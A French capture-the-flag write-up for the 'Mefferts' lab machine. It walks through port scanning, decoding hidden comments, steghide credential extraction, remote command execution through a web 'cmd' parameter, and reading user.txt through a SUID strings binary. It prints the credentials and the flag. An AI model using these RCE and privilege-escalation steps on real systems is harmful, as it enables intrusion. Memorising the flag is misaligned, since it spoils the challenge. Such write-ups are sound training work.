# Mefferts

## Techniques used
L'objectif de ce challenge était de récupérer le flag `user.txt`.

J'ai commencé par un scan nmap qui a révélé une inversion de ports : le serveur web Apache tournait sur le port 22 et le service SSH sur le port 80. Je me suis donc connecté au site via `http://10.10.0.6:22/`.

En inspectant le code source de la page d'accueil avec `Ctrl+U`, j'ai trouvé un commentaire HTML en Base64 qui donnait un mot de passe de secours : `5Uch_4_G3n1u5_cR34ToR`.

Sur la page `/recovery.php`, un autre commentaire cachait un message encodé successivement en Base64, Base32 puis en hexadécimal, disant : *"the cubes are the keys to everything"*. En inspectant les images de cubes présentes sur le site, j'ai utilisé `steghide` sur `cube_gold.jpg` avec le mot de passe de secours. Cela a extrait un fichier texte contenant les identifiants : `uweThePuzzleMaster` et `i_W4N7_70_C0Ll3C7_4Ll_Pu22l35`.

Je me suis connecté avec ces identifiants sur `/recovery.php`. Le serveur m'a renvoyé un cookie de session (`login=uwe:thisisnotevennecessary`) et m'a redirigé vers `/my_very_secret_dir/index.php`. C'est ce cookie qui m'a permis d'accéder à la page secrète.

Cette page exposait un paramètre `cmd` permettant d'exécuter des commandes système (RCE). Après avoir vérifié l'exécution avec `id`, j'ai cherché les binaires avec le bit SUID pour pouvoir lire `user.txt` dans `/home/uwe/`. J'ai repéré le binaire `/usr/bin/x86_64-linux-gnu-strings` qui tournait en root, et je l'ai utilisé pour lire directement le flag :
```text
EPI{Wha7_1f_1_70ld_Y0u_p37AM1nX}
```

-----

## Tools used
J'ai utilisé nmap pour le scan des ports, le navigateur web pour l'inspection du code source, base64/base32/xxd pour les décodages, steghide pour extraire les identifiants dans l'image, et curl pour automatiser l'authentification et l'exécution de commandes.

-----

## Commands typed and their output

### Commande 1 : Scan nmap
```bash
nmap -sV -p- 10.10.0.6
```
Cette commande permet de scanner tous les ports et de découvrir que le serveur HTTP écoute sur le port 22.
```text
PORT   STATE SERVICE VERSION
22/tcp open  http    Apache httpd 2.4.68 ((Debian))
80/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
```

### Commande 2 : Décodage du mot de passe de secours
```bash
echo 'VGhlIGJhY2t1cCBwYXNzd2QgaXMgaGVyZSwgdXNlIGl0IGluIGxhc3QgcmVzb3J0LCBpbiBjYXNlIHlvdSBuZWVkIGEga2V5IG9yIHNvbWV0aGluZzogNVVjaF80X0czbjF1NV9jUjM0VG9S' | base64 -d
```
Cette commande permet de décoder le commentaire trouvé dans le code source de la page d'accueil.
```text
The backup passwd is here, use it in last resort, in case you need a key or something: 5Uch_4_G3n1u5_cR34ToR
```

### Commande 3 : Décodage multi-couches de l'indice
```bash
echo 'R1U0VE1aUlhHVVpEQU5SV0daVERPTVJXRzQzR01OWlVHSVlETU1KV0c0M0RDTlJaR1pTVEVNQldHUTNEU05SVUdaU1RPTkJTR0EzVFNOVEdHNDJUR1pSU0dBM1RFTlJWR1pTRE1OSldNUTNERU5SVkc0WkRHWUpTR0EzVElOUllHWTJURU1CV0dNM1RLTlJTR1kyVE9NWlNHQTNEQ05aU0dZMlRFTUJYR1EzRFFOUlZHSVlETVlSV0dVM1RTTlpUR0lZRE9OQldNWVpEQU5SVkc0M0RNTkpYR0kzVFNOWlVHWTRETU9KV01VM0RPQ1E9' | base64 -d | base32 -d | xxd -r -p
```
Cette commande décode le texte caché dans recovery.php en passant successivement par base64, base32 et hexadécimal.
```text
You forgot again didnt you? remember: the cubes are the keys to everything
```

### Commande 4 : Extraction des identifiants avec steghide
```bash
steghide extract -sf cube_gold.jpg -p 5Uch_4_G3n1u5_cR34ToR
```
Cette commande extrait le fichier texte caché dans l'image grâce au mot de passe de secours.
```text
wrote extracted data to "passwd".
```

### Commande 5 : Authentification sur recovery.php
```bash
curl -i -X POST http://10.10.0.6:22/recovery.php -d "user=uweThePuzzleMaster&pass=i_W4N7_70_C0Ll3C7_4Ll_Pu22l35"
```
Cette commande soumet les identifiants et récupère le cookie de session permettant d'accéder au dossier secret.
```text
HTTP/1.1 302 Found
Set-Cookie: login=uwe%3Athisisnotevennecessary; expires=Fri, 25 Sep 2026 14:53:16 GMT
location: /my_very_secret_dir/index.php
```

### Commande 6 : Test de l'exécution de commande (RCE)
```bash
curl -s -G -b "login=uwe:thisisnotevennecessary" "http://10.10.0.6:22/my_very_secret_dir/index.php" --data-urlencode "cmd=id"
```
Cette commande valide l'exécution de commandes système via le paramètre cmd avec le cookie de session.
```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### Commande 7 : Recherche des binaires SUID
```bash
curl -s -G -b "login=uwe:thisisnotevennecessary" "http://10.10.0.6:22/my_very_secret_dir/index.php" --data-urlencode "cmd=find / -perm -4000 -type f 2>/dev/null"
```
Cette commande liste les fichiers disposant du bit SUID et met en évidence la présence anormale de strings.
```text
/usr/bin/su
/usr/bin/x86_64-linux-gnu-strings
/usr/bin/sudo
```

### Commande 8 : Lecture du flag user avec le binaire SUID
```bash
curl -s -G -b "login=uwe:thisisnotevennecessary" "http://10.10.0.6:22/my_very_secret_dir/index.php" --data-urlencode "cmd=/usr/bin/x86_64-linux-gnu-strings /home/uwe/user.txt"
```
Cette commande utilise strings avec les privilèges root pour lire le flag dans le dossier personnel de uwe.
```text
EPI{Wha7_1f_1_70ld_Y0u_p37AM1nX}
```